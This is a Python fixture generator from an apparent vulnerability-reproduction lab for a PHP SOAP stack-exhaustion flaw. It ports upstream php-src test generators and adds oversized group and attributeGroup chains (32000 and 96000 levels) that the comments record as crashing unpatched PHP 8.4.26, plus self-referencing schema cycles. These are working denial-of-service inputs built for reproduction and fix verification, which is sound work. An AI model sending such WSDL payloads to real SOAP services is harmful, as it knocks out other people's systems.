#!/usr/bin/env python3
"""CVE-2026-151056 - generate the WSDL fixtures the victim serves and the request table posts.

Why the fixtures are generated instead of written
-------------------------------------------------
php-src ships the reference material for GHSA-2j6r-mvv5-p6pf as two `.phpt` drivers
(`ext/soap/tests/GHSA-2j6r-mvv5-p6pf.phpt` and `-attrgroup.phpt`) that *build* their WSDL at run
time from generator functions (`chain()`, `siblings()`, `server()`) and a heredoc template, then
assert what `SoapClient`/`SoapServer` answer. Unlike GHSA-m3cq-rxj5-32q9 - whose fixtures are
plain `.wsdl`/`.xsd` files this repo could vendor as-is (lab/php-151055/ref/) - the bytes this CVE
is about only exist once the generator runs. Hand-writing them is how a lane ends up testing a
document of its own invention, so this file does two things and nothing else:

  * the **templates** are extracted from the vendored `.phpt` text at the byte level (the heredoc
    body, dedented by the closing marker's indentation exactly as PHP's flexible heredoc does) -
    not retyped, so a reviewer can diff `src/wsdl/group-chain-600.wsdl` against
    `ref/GHSA-2j6r-mvv5-p6pf.phpt` and see the same lines;
  * the **generator functions** are ports of upstream's `chain()` / `siblings()` / `server()`
    (the docstring of each shows the PHP it was ported from), plus the lane's own extra sizes
    marked `lane` in `fixtures.json`, because upstream's table stops at 1000 groups while the
    advisory's own crash threshold on a branch that has no depth limit is "some tens of
    thousands" - the sizes upstream never generates are exactly the ones that must be measured on
    8.4.26 to show the crash at all.

    ./gen_fixtures.py                     # write src/wsdl/*.wsdl + src/wsdl/fixtures.json
    ./gen_fixtures.py --check             # regenerate in memory and fail if the files moved
    ./gen_fixtures.py --dump              # the fixture table without writing
"""
from __future__ import annotations

import json
import os
import re
import sys
from pathlib import Path

LANE = Path(os.path.dirname(os.path.abspath(__file__)))
REF = LANE / "ref"
SRC = LANE / "src" / "wsdl"

# upstream's chain(), PHP-8.4 ext/soap/tests/GHSA-2j6r-mvv5-p6pf.phpt:9-19
#
#   for ($i = 1; $i <= $n; $i++) {
#       $inner = $i < $n ? '<group ref="tns:g' . ($i + 1) . '"/>' : '<element name="leaf" type="string"/>';
#       $groups[] = '<group name="g' . $i . '">' . str_repeat('<sequence>', $sequences) . $inner
#                 . str_repeat('</sequence>', $sequences) . '</group>';
#   }
#   return implode('', $reverse ? array_reverse($groups) : $groups);
def chain(n: int, sequences: int = 1, reverse: bool = False) -> str:
    groups = []
    for i in range(1, n + 1):
        inner = ('<group ref="tns:g%d"/>' % (i + 1) if i < n
                 else '<element name="leaf" type="string"/>')
        groups.append('<group name="g%d">%s%s%s</group>'
                      % (i, "<sequence>" * sequences, inner, "</sequence>" * sequences))
    if reverse:
        groups.reverse()
    return "".join(groups)


# upstream's siblings(), same file:21-29
#
#   for ($i = 1; $i <= $n; $i++) {
#       $groups .= '<group name="s' . $i . '"><sequence><element name="e' . $i . '" type="string"/></sequence></group>';
#   }
#   return $groups . '<group name="g1"><sequence>'
#                  . '<group ref="tns:s1"/><group ref="tns:s' . $n . '"/></sequence></group>';
#   (the two-line wrap is ruff E501 only - PHP allows a newline there, the tokens are unchanged)
def siblings(n: int) -> str:
    groups = "".join('<group name="s%d"><sequence><element name="e%d" type="string"/></sequence></group>'
                     % (i, i) for i in range(1, n + 1))
    return groups + ('<group name="g1"><sequence><group ref="tns:s1"/><group ref="tns:s%d"/>'
                     '</sequence></group>' % n)


# upstream's server(), GHSA-2j6r-mvv5-p6pf-attrgroup.phpt:9-16
#
#   for ($i = 1; $i <= $n; $i++) {
#       $inner = $i < $n ? '<attributeGroup ref="tns:A' . ($i + 1) . '"/>' : '';
#       $groups .= '<attributeGroup name="A' . $i . '"><attribute name="a'
#                  . $i . '" type="string"/>' . $inner . '</attributeGroup>';
#   }
#   (same E501 wrap as siblings() above)
def attrgroup_chain(n: int) -> str:
    groups = ""
    for i in range(1, n + 1):
        inner = '<attributeGroup ref="tns:A%d"/>' % (i + 1) if i < n else ""
        groups += ('<attributeGroup name="A%d"><attribute name="a%d" type="string"/>%s'
                   '</attributeGroup>' % (i, i, inner))
    return groups


def phpt_file_section(phpt_name: str) -> str:
    """The `--FILE--` section of a vendored .phpt, verbatim."""
    text = (REF / phpt_name).read_text()
    match = re.search(r"(?m)^--FILE--\n(.*?)(?=^--(?:CLEAN|EXPECT|EXPECTF)--)", text, re.S)
    if not match:
        raise SystemExit("%s has no --FILE-- section" % phpt_name)
    return match.group(1)


def heredoc_body(section: str, marker: str = "WSDL") -> str:
    """The body of `<<<WSDL ... WSDL);`, dedented by the closing marker's indentation.

    PHP 7.3+ flexible heredoc removes the closing marker's leading whitespace from every line of
    the body, so that is the only correct way to take a template out of a .phpt: taking the raw
    lines keeps four spaces of indentation on every line of the document and produces a file the
    reference driver never writes.
    """
    lines = section.splitlines()
    try:
        start = next(i for i, line in enumerate(lines) if ("%s%s" % ("<<<", marker)) in line)
    except StopIteration:
        raise SystemExit("no <<<%s heredoc in the vendored section" % marker)
    end = next(i for i in range(start + 1, len(lines))
               if re.match(r"^\s*%s\b" % re.escape(marker), lines[i]))
    indent = re.match(r"^\s*", lines[end]).group(0)
    out = []
    for line in lines[start + 1:end]:
        if line.startswith(indent):
            out.append(line[len(indent):])
        elif not line.strip():
            out.append("")
        else:                                     # less-indented than the marker: keep as-is
            out.append(line.lstrip() if line.lstrip() != line else line)
    return "\n".join(out)


def php_single_quoted(section: str, var: str) -> str:
    """The value of `$var = '...';` in the vendored section, verbatim (the selfref fixtures)."""
    match = re.search(r"%s = '(.*?)';\n\$file" % re.escape(var), section, re.S)
    if not match:
        raise SystemExit("no %s string in the vendored section" % var)
    return match.group(1)


# name -> (source .phpt, upstream case name, generated body)
#
# The `upstream` rows are every case the two vendored drivers run. The `lane` rows exist because
# upstream's largest chain is 1000 groups and the fix's error arrives at ~600, while the crash the
# GHSA describes on a branch without the limit needs "some tens of thousands" - so the sizes that
# actually demonstrate the crash on 8.4.26 are the lane's own, generated by upstream's generator.
def fixtures() -> dict[str, str]:
    group_tpl = heredoc_body(phpt_file_section("GHSA-2j6r-mvv5-p6pf.phpt"))
    attrgroup_tpl = heredoc_body(phpt_file_section("GHSA-2j6r-mvv5-p6pf-attrgroup.phpt"))
    out: dict[str, str] = {
        # every case in ref/GHSA-2j6r-mvv5-p6pf.phpt's $cases table
        "group-chain-10.wsdl": group_tpl.replace("$groups", chain(10)),
        "group-chain-500.wsdl": group_tpl.replace("$groups", chain(500)),
        "group-chain-600.wsdl": group_tpl.replace("$groups", chain(600)),
        "group-chain-600-rev.wsdl": group_tpl.replace("$groups", chain(600, reverse=True)),
        "group-chain-1000-rev.wsdl": group_tpl.replace("$groups", chain(1000, reverse=True)),
        "group-chain-63x30.wsdl": group_tpl.replace("$groups", chain(63, sequences=30)),
        "group-siblings-5000.wsdl": group_tpl.replace("$groups", siblings(5000)),
        # every case in ref/GHSA-2j6r-mvv5-p6pf-attrgroup.phpt (server(10|2000|2100))
        "attrgroup-chain-10.wsdl": attrgroup_tpl.replace("$groups", attrgroup_chain(10)),
        "attrgroup-chain-2000.wsdl": attrgroup_tpl.replace("$groups", attrgroup_chain(2000)),
        "attrgroup-chain-2100.wsdl": attrgroup_tpl.replace("$groups", attrgroup_chain(2100)),
        # the cycle fixtures: the WSDL strings of the two selfref drivers, vendored verbatim. The
        # GHSA's "Affected versions" paragraph claims 8.4.26 already rejects these two (a check
        # that landed in an earlier release) while 8.2/8.3 crash - a claim made from code
        # inspection, so the lane measures it on the arm rather than quoting it.
        "group-cycle.wsdl": php_single_quoted(phpt_file_section("schema-selfref-group.phpt"),
                                              "$wsdl"),
        "attrgroup-cycle.wsdl": php_single_quoted(
            phpt_file_section("schema-selfref-attrgroup.phpt"), "$wsdl"),
    }
    # The lane's own sizes, produced by the same generators upstream ships. Two, chosen by
    # measurement rather than by taste (both measured 2026-12-19 with `php -d
    # soap.wsdl_cache_enabled=0 -r 'new SoapClient($argv[1])'` on the 8.4.26 image that
    # lab/php-151055 built, and again on this lane's own arms):
    #
    #   xsd:group chain          loads at 30000 (102 ms), SIGSEGVs at 31000 and at 32000 (81 ms)
    #   xsd:attributeGroup ref   loads at 64000 (306 ms), SIGSEGVs at 96000 (251 ms)
    #
    # i.e. the pre-fix recursion burns ~260 bytes of the 8 MiB stack per group level and ~85 per
    # attributeGroup level, which is why one construct dies at ~31k and the other at ~96k while
    # the *fixed* engine refuses both at its 2048-level limit. The intermediate sizes upstream
    # never wrote (2000..16000) are reproducible from `chain(n)` and are not committed: a fixture
    # is only worth a commit if a row of the request table posts it.
    out["group-chain-32000.wsdl"] = group_tpl.replace("$groups", chain(32000))
    out["attrgroup-chain-96000.wsdl"] = attrgroup_tpl.replace("$groups", attrgroup_chain(96000))
    return out


SOURCES = {
    "group": "ref/GHSA-2j6r-mvv5-p6pf.phpt (ext/soap/tests/GHSA-2j6r-mvv5-p6pf.phpt, php-src PHP-8.4)",
    "attrgroup": "ref/GHSA-2j6r-mvv5-p6pf-attrgroup.phpt",
    "cycle-group": "ref/schema-selfref-group.phpt",
    "cycle-attrgroup": "ref/schema-selfref-attrgroup.phpt",
}


def provenance(name: str) -> tuple[str, str]:
    """(source ref, upstream case label) for one fixture name."""
    stem = name.replace(".wsdl", "")
    if stem.startswith("attrgroup-chain"):
        n = stem.split("-")[-1]
        upstream_attrgroup_cases = {"10": "server(10)", "2000": "server(2000)",
                                    "2100": "server(2100)"}
        if n in upstream_attrgroup_cases:
            return SOURCES["attrgroup"], upstream_attrgroup_cases[n]
        return SOURCES["attrgroup"] + " [generator], lane size", "server(%s)" % n
    if stem == "attrgroup-cycle":
        return SOURCES["cycle-attrgroup"], "the driver's $wsdl string"
    if stem == "group-cycle":
        return SOURCES["cycle-group"], "the driver's $wsdl string"
    if stem.startswith("group-siblings"):
        return SOURCES["group"], "siblings(%s)" % stem.split("-")[-1]
    case = stem.replace("group-chain-", "")
    upstream_cases = {"10": "chain(10)", "500": "chain(500)", "600": "chain(600)",
                      "600-rev": "chain(600, reverse: true)",
                      "1000-rev": "chain(1000, reverse: true)",
                      "63x30": "chain(63, sequences: 30)"}
    if case in upstream_cases:
        return SOURCES["group"], upstream_cases[case]
    return SOURCES["group"] + " [generator], lane size", "chain(%s)" % case


def build() -> dict:
    """The fixture table as data: name -> {sha256, bytes, source, upstream_case}."""
    import hashlib                                           # noqa: PLC0415
    table = {}
    for name, body in fixtures().items():
        source, case = provenance(name)
        table[name] = {"sha256": hashlib.sha256(body.encode("utf-8")).hexdigest(),
                       "bytes": len(body.encode("utf-8")), "source": source,
                       "upstream_case": case}
    return table


def write() -> None:
    SRC.mkdir(parents=True, exist_ok=True)
    table = build()
    for name, body in fixtures().items():
        (SRC / name).write_text(body)
    (SRC / "fixtures.json").write_text(json.dumps(table, indent=2, sort_keys=True) + "\n")
    print("wrote %d fixtures to %s" % (len(table), SRC))
    for name in sorted(table):
        print("  %-28s %9d bytes  %s" % (name, table[name]["bytes"], table[name]["sha256"][:12]))


def check() -> int:
    """Fail if the files on disk are not what this generator produces (the sibling --check-sync rule)."""
    if not SRC.exists():
        print("MISSING  %s - run gen_fixtures.py" % SRC)
        return 1
    table = build()
    problems = []
    for name, meta in table.items():
        path = SRC / name
        if not path.exists():
            problems.append("%s missing" % name)
        elif path.read_text() != fixtures()[name]:
            problems.append("%s differs from the generator's output" % name)
    recorded_path = SRC / "fixtures.json"
    if recorded_path.exists():
        recorded = json.loads(recorded_path.read_text())
        if recorded != table:
            problems.append("fixtures.json differs from the table above")
    else:
        problems.append("fixtures.json missing")
    for p in problems:
        print("DRIFTED  " + p)
    print("%s: %d fixtures, %d problems" % ("in sync" if not problems else "drifted",
                                            len(table), len(problems)))
    return 0 if not problems else 1


def main(argv=None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    if "--check" in argv:
        return check()
    if "--dump" in argv:
        print(json.dumps(build(), indent=2, sort_keys=True))
        return 0
    write()
    return 0


if __name__ == "__main__":
    sys.exit(main())
